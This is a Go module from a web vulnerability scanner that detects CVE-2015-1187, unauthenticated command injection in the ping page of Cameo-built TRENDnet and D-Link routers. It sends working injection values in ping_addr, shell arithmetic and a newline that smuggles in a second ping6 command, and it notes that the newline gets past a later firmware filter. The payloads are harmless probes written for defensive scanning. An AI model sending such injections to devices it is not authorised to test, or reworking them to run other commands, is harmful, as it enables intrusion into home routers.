package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Trendnet{}) }

const (
	ruleCCPPing = "app.trendnet.cve-2015-1187"
	// ccpWait is how long a ping gets before its result is asked for.
	ccpWait = 1500 * time.Millisecond
)

// ccpServer is the web server of the routers built by Cameo.
var ccpServer = regexp.MustCompile(`^(jjhttpd)\b`)

// Trendnet checks the routers Cameo built for TRENDnet and D-Link
// (TEW-731BR, DIR-626L, DIR-636L, DIR-808L, DIR-810L, DIR-820L, DIR-826L,
// DIR-830L, DIR-836L), whose settings pages are *.ccp, for CVE-2015-1187:
// ping.ccp, which asks for no sign-in, puts ping_addr in a shell command.
// The probe's address is arithmetic whose result is 1, so that ping6 gets
// ::1, the router itself, and the page then says the ping succeeded; with
// arithmetic for 2, an address nothing has, it says it failed. Only a shell
// works either out. 2.02b01 refuses "$" and the other characters of the
// first releases' exploits but not a newline, after which a second ping6
// runs: the same is then shown with that.
//
// Validated on the TEW-731BR 2.01b01 and 2.02b01 in test/labs/firmware. D-Link's haven't been tried: their programs don't
// start without the hardware.
type Trendnet struct{}

func (Trendnet) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.trendnet",
		Name: "TRENDnet and D-Link ping command injection (CVE-2015-1187)",
		Description: "On TRENDnet and D-Link routers whose settings pages are .ccp, has the ping page, which asks for no sign-in, " +
			"ping an address that a shell has to work out: the router's own, and one nothing has.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "trendnet", "dlink", "device", "cmdi", "rce"},
		Rules:         []string{ruleCCPPing},
	}
}

func (Trendnet) Run(ctx context.Context, env *engine.Env) error {
	_, ccp := pageHeader(env, "Server", ccpServer)
	for _, ex := range pages(env) {
		ccp = ccp || bytes.Contains(ex.Body, []byte(".ccp")) || bytes.Contains(ex.Body, []byte("ccpObject.js"))
	}
	if !ccp {
		return nil
	}
	u := env.Target.Scheme + "://" + env.Target.Host + "/ping.ccp"
	for _, way := range ccpWays {
		ex, payload := ccpShown(ctx, env, u, way.addr)
		if ex == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload, ev.Highlight = "ccp_act=ping_v6&ping_addr="+payload, ccpSuccess
		ev.Data = map[string]string{"shown": way.shown}
		env.Emit(finding.Finding{RuleID: ruleCCPPing, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodPost, Parameter: "ping_addr", ParameterIn: "body"}, Evidence: ev})
		return nil
	}
	return nil
}

// ccpWays are ways to have the shell ping ::<last>.
var ccpWays = []struct {
	addr  func(last int) string
	shown string
}{
	{func(last int) string {
		n := inject.Number(100000, 499999)
		return "::$((" + strconv.Itoa(n+last) + "-" + strconv.Itoa(n) + "))"
	}, "given arithmetic for an address, the page pinged ::1, the router itself, and succeeded; " +
		"arithmetic for ::2 failed. Twice, with other numbers: a shell worked them out"},
	{func(last int) string { return "::2\nping6 -c 1 ::" + strconv.Itoa(last) },
		"given ::2, an address nothing has, then a newline and a second ping6 command for ::1, the router itself, the page " +
			"said the ping succeeded; with ::2 in the second command too, it failed. Twice: a shell ran the second line. " +
			"This release refuses the characters of the first exploits, but not a newline"},
}

// ccpShown returns the answer that shows the address's command ran, and the
// address: a ping of ::1 that succeeds after one of ::2 failed, twice.
func ccpShown(ctx context.Context, env *engine.Env, u string, addr func(last int) string) (*httpx.Exchange, string) {
	var ex *httpx.Exchange
	var payload string
	for range 2 {
		if ex = ccpPing(ctx, env, u, addr(2)); ex == nil || !bytes.Contains(ex.Body, []byte(ccpFail)) {
			return nil, ""
		}
		payload = addr(1)
		if ex = ccpPing(ctx, env, u, payload); ex == nil || !bytes.Contains(ex.Body, []byte(ccpSuccess)) {
			return nil, ""
		}
	}
	return ex, payload
}

const (
	ccpSuccess = "<ping_result>success</ping_result>"
	ccpFail    = "<ping_result>fail</ping_result>"
)

// ccpPing has the page ping addr, and returns the answer with the result.
func ccpPing(ctx context.Context, env *engine.Env, u, addr string) *httpx.Exchange {
	post := func(v url.Values) (*httpx.Exchange, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(v.Encode()))
		if err != nil {
			return nil, err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		return env.HTTP.Do(req)
	}
	ex, err := post(url.Values{"ccp_act": {"ping_v6"}, "ping_addr": {addr}})
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("<root>")) {
		return nil // a sign-in, or another page
	}
	for range 6 {
		select {
		case <-ctx.Done():
			return nil
		case <-time.After(ccpWait):
		}
		ex, err := post(url.Values{"ccp_act": {"queryPingV6Ret"}})
		if err != nil {
			return nil
		}
		if bytes.Contains(ex.Body, []byte(ccpSuccess)) || bytes.Contains(ex.Body, []byte(ccpFail)) {
			return ex
		}
	}
	return nil
}
